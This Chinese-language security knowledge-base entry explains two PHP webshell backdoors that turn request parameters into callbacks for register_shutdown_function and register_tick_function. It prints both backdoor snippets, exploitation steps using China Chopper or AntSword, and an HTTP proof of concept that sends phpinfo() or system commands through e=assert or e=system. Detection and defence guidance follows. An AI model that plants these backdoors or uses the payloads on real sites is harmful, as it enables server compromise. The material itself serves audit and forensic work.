---
id: web-php-rce-webshell-register-shutdown-tick-function-callback
title: PHP 回调注册型 WebShell：register_shutdown_function($e, $_REQUEST[...]) 在脚本结束、register_tick_function + declare(ticks=1) 在每个 tick 把请求参数 $e 当回调执行 assert
type: scenario
domain: web
path: web/php/rce
technique: register-shutdown-tick-function-request-callback-webshell
tags:
- php
- webshell
- rce
- callback
- register-shutdown-function
- register-tick-function
- declare-ticks
- dynamic-call
- code-audit
- obfuscation
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1424
  verified_at: '2026-12-20T13:07:08+08:00'
  notes: 已对照原文两段源码核对；register_shutdown_function($e, $_REQUEST['REQUEST']) 与 declare(ticks=1)+register_tick_function($e, $_REQUEST['GET'])、e=assert 用法及 /pomo/no.php、/hack/static/css.php 路径均与原文一致
url: /docs/web/php/rce/web-php-rce-webshell-register-shutdown-tick-function-callback/
draft: false
kb_aliases:
- register_shutdown_function 一句话
- register_tick_function webshell
- declare(ticks=1) 后门
- 脚本结束回调木马
- tick 回调木马
- e 参数当函数名
- REQUEST 参数当代码
- GET 参数当代码
---

## 一句话结论

两种靠“把请求参数注册成 PHP 生命周期回调”的一句话后门：① `$e = $_REQUEST['e']; register_shutdown_function($e, $_REQUEST['REQUEST']);` —— 脚本执行结束（或 exit/致命错误）时 PHP 调用 `$e($_REQUEST['REQUEST'])`，请求 `e=assert` + `REQUEST=<代码>` 即执行；② `$e = $_REQUEST['e']; declare(ticks=1); register_tick_function($e, $_REQUEST['GET']);` —— 每个 tick（`ticks=1` 即每条可计时语句）调用 `$e($_REQUEST['GET'])`，请求 `e=assert` + `GET=<代码>` 即执行。两段源码里都没有 assert/eval 字面量，函数名与代码全部来自请求。

## 原理

- **register_shutdown_function 后门**：
  ```php
  error_reporting(0);
  $e = $_REQUEST['e'];
  register_shutdown_function($e, $_REQUEST['REQUEST']);
  ```
  `register_shutdown_function(callable $callback, mixed ...$args)` 注册“脚本中止时执行”的函数（PHP 中止三种情况：执行完成、exit/die、致命错误）。请求参数 `$e` 作回调、`$_REQUEST['REQUEST']` 作实参 → 结束时调用 `$e($_REQUEST['REQUEST'])`。`e=assert` 时即 `assert($_REQUEST['REQUEST'])`（PHP 5/7.0 字符串断言）。
- **register_tick_function 后门**：
  ```php
  $e = $_REQUEST['e'];
  declare(ticks=1);
  register_tick_function($e, $_REQUEST['GET']);
  ```
  `register_tick_function(callable $function, mixed ...$args)` 必须与 `declare(ticks=N)` 配合：PHP 每执行 N 条可计时的低级语句触发一个 tick，每个 tick 调用一次已注册的函数。`ticks=1` 时每条语句都会触发 `$e($_REQUEST['GET'])` → `e=assert` 即 `assert($_REQUEST['GET'])`。
- **分析要点（溯源场景）**：两段代码里看不到 `assert`/`eval`/`$_POST[` 等敏感字面量；识别方法是看回调注册函数的第一参数是否来自请求（决定函数名）、后续参数是否来自请求（决定代码/命令）。原文的连接方式：`?e=assert` + 另一参数（REQUEST 或 GET）放 PHP 代码，用菜刀连地址带 `e=assert`、密码为对应参数名。
- **版本边界**：字符串 assert 在 PHP 5.x / 7.0 可用，PHP 7.1 起「字符串参数的动态断言」被禁、PHP 8 移除 assert 字符串求值；换 `e=system`、实参传系统命令在任意版本仍可用（输出在脚本结束时打印）。`eval` 是语言构造器，不能当回调/可变函数调用，不能用 `e=eval`。

## 触发条件

- 站点存在此类后门文件：`register_shutdown_function` / `register_tick_function` 的第一参数是请求变量、实参也来自请求（或 `declare(ticks=…)` 与请求变量同现）。
- 请求可控制 `e` 与对应实参参数名。
- PHP 5/7.0（assert 字符串求值可用）时可执行任意 PHP；其它版本可用 `system`/`passthru` 等单参函数执行命令。

## 利用步骤

1. 在可疑源码/日志中发现 `register_shutdown_function($e, $_REQUEST['REQUEST'])`：确认 `e` 为函数名、`REQUEST` 为实参；或发现 `declare(ticks=1); register_tick_function($e, $_REQUEST['GET'])`：`e` 为函数名、`GET` 为实参。
2. shutdown 版请求 `?e=assert`，再以 POST/GET 传 `REQUEST=phpinfo();`（或 `system('id');`）。
3. tick 版请求 `?e=assert`，传 `GET=phpinfo();`。
4. 用菜刀/蚁剑连接时 URL 带 `e=assert`，密码填对应参数名（REQUEST / GET）。

## PoC

```http
# shutdown 版（脚本结束时触发）
POST /pomo/no.php?e=assert HTTP/1.1
Content-Type: application/x-www-form-urlencoded

REQUEST=phpinfo();

# tick 版（每条语句触发）
POST /hack/static/css.php?e=assert HTTP/1.1
Content-Type: application/x-www-form-urlencoded

GET=phpinfo();
```

（assert 字符串求值仅 PHP 5/7.0；其它版本可 `e=system` 后实参传系统命令。）

## 变体与关联

- 同族“请求参数当 callable”的回调型 webshell：array_filter/array_map/uasort（`web-php-rce-webshell-array-filter-base64-callback-params`）、冷门回调 sink（`web-php-rce-webshell-obscure-callback-uintersect`）、可变函数一句话（`web-php-rce-obfuscated-backdoor-variable-function-tricks`）。
- `register_shutdown_function` 还常见于“致命错误/超时后仍执行”的免杀写法（`web-php-rce-webshell-simulated-taint-controlflow-fatal-shutdown`）以及析构/异常回调变体。
- eval 不能作可变函数/回调；assert 字符串参数自 PHP 7.1 起禁用，详见 `web-php-rce-webshell-eval-assert-variable-function-version`。

## 检测与防御

- 静态查杀规则：`register_shutdown_function`/`register_tick_function` 第一参数为请求变量（或 `base64_decode` 等表达式），或第二参数来自请求；`declare(ticks=` 与请求变量同文件出现。
- 文件完整性监控与 Web 目录写权限收敛；从上传/写文件入口回溯后门来源。
- 访问日志/流量中检索 `e=assert`、`e=system` 类参数；WAF 对请求参数值为函数名（assert/system）的请求告警。
- 根本修复：升级 PHP（7.1+ 禁字符串 assert）只能缓解 assert 写法，`system` 等仍可用，需靠删除后门与修复入侵入口。
